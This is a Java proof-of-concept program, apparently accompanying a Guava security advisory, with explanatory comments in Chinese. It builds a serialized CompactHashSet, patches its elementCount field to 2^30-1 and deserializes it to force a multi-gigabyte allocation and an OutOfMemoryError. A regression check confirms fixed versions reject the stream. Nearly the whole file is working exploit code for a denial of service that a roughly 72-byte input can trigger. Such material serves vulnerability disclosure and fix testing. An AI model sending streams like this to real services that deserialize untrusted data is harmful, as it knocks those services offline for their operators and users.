import java.io.*;
import java.lang.reflect.*;
import java.nio.charset.StandardCharsets;
import java.util.Set;

/**
 * CVE-2026-102554 / GHSA-xxph-c9ww-hj94 PoC.
 *
 * 原理：Guava 的 CompactHashSet / CompactHashMap 在 readObject() 中读取流里携带的
 * "elementCount"，并按该值预分配底层数组（受影响版本只校验 >= 0）。
 * 把 elementCount 改成 CompactHashing.MAX_SIZE (2^30-1)，
 * 一个 ~72 字节的流即可触发数 GB 分配 -> OutOfMemoryError (DoS)。
 *
 * 修复版本 (>= 33.7.2) 把该值 clamp 到 256，恶意流会以 IOException 结束。
 *
 * 用法:
 *   javac -cp guava-<ver>-jre.jar CompactHashSetDeserPoc.java
 *   java -Xmx128m -cp guava-<ver>-jre.jar:. CompactHashSetDeserPoc
 */
public class CompactHashSetDeserPoc {

  static final String CLASS_NAME = "com.google.common.collect.CompactHashSet";
  static final int MALICIOUS_COUNT = 0x3FFFFFFF; // CompactHashing.MAX_SIZE

  public static void main(String[] args) throws Exception {
    Object set = newSet(1);
    ByteArrayOutputStream bo = new ByteArrayOutputStream();
    try (ObjectOutputStream o = new ObjectOutputStream(bo)) {
      o.writeObject(set);
    }
    byte[] good = bo.toByteArray();

    int countOffset = locateElementCount(good);
    System.out.println("[info] legit stream bytes     = " + good.length);
    System.out.println("[info] elementCount field at  = offset " + countOffset
        + " (value " + readInt(good, countOffset) + ")");

    byte[] evil = good.clone();
    writeInt(evil, countOffset, MALICIOUS_COUNT);
    System.out.println("[info] malicious stream bytes = " + evil.length
        + " (declared elementCount = " + MALICIOUS_COUNT + ")");

    long t0 = System.currentTimeMillis();
    try {
      Object o = new ObjectInputStream(new ByteArrayInputStream(evil)).readObject();
      System.out.println("[result] deserialized OK (unexpected!): " + o);
    } catch (Throwable t) {
      System.out.println("[result] " + t.getClass().getName() + ": " + t.getMessage());
    }
    System.out.println("[result] elapsed ms = " + (System.currentTimeMillis() - t0));

    Object big = newSet(5000);
    ByteArrayOutputStream bo2 = new ByteArrayOutputStream();
    try (ObjectOutputStream o = new ObjectOutputStream(bo2)) {
      o.writeObject(big);
    }
    Object back = new ObjectInputStream(new ByteArrayInputStream(bo2.toByteArray())).readObject();
    System.out.println("[regression] legit round-trip size = " + ((Set<?>) back).size());
  }

  /**
   * CompactHashSet 序列化布局（所有字段都是 transient，defaultWriteObject() 不写字段数据）：
   *   TC_OBJECT | TC_CLASSDESC | utf(className) | serialVersionUID(8) | flags(1) | fieldCount(2)
   *   | TC_ENDBLOCKDATA(0x78) | TC_NULL(0x70) | TC_BLOCKDATA(0x77) | len(1) | elementCount(4, 大端) | 元素...
   */
  static int locateElementCount(byte[] b) {
    byte[] name = CLASS_NAME.getBytes(StandardCharsets.UTF_8);
    int nameIdx = indexOf(b, name);
    if (nameIdx < 0) {
      throw new IllegalStateException("class name not found in stream");
    }
    int p = nameIdx + name.length; // 类名之后
    p += 8;                         // serialVersionUID
    p += 1;                         // classDescFlags
    p += 2;                         // 字段数
    if ((b[p] & 0xFF) != 0x78) {
      throw new IllegalStateException("expected TC_ENDBLOCKDATA at " + p);
    }
    p += 1;
    if ((b[p] & 0xFF) == 0x70) {
      p += 1;                       // 可选的 TC_NULL
    }
    if ((b[p] & 0xFF) != 0x77) {
      throw new IllegalStateException("expected TC_BLOCKDATA at " + p);
    }
    p += 1;
    int blockLen = b[p] & 0xFF;
    p += 1;
    if (blockLen != 4) {
      throw new IllegalStateException("unexpected block length " + blockLen);
    }
    return p;                       // elementCount 的偏移
  }

  static int indexOf(byte[] hay, byte[] needle) {
    outer:
    for (int i = 0; i + needle.length <= hay.length; i++) {
      for (int j = 0; j < needle.length; j++) {
        if (hay[i + j] != needle[j]) {
          continue outer;
        }
      }
      return i;
    }
    return -1;
  }

  /** Java 序列化中的 int 为大端序。 */
  static int readInt(byte[] b, int off) {
    return ((b[off] & 0xFF) << 24) | ((b[off + 1] & 0xFF) << 16)
        | ((b[off + 2] & 0xFF) << 8) | (b[off + 3] & 0xFF);
  }

  static void writeInt(byte[] b, int off, int v) {
    b[off] = (byte) (v >>> 24);
    b[off + 1] = (byte) (v >>> 16);
    b[off + 2] = (byte) (v >>> 8);
    b[off + 3] = (byte) v;
  }

  @SuppressWarnings("unchecked")
  static Object newSet(int n) throws Exception {
    Class<?> cls = Class.forName(CLASS_NAME);
    Method create = cls.getDeclaredMethod("create");
    create.setAccessible(true);
    Object s = create.invoke(null);
    Method add = cls.getDeclaredMethod("add", Object.class);
    add.setAccessible(true);
    for (int i = 0; i < n; i++) {
      add.invoke(s, "A" + i);
    }
    return s;
  }
}
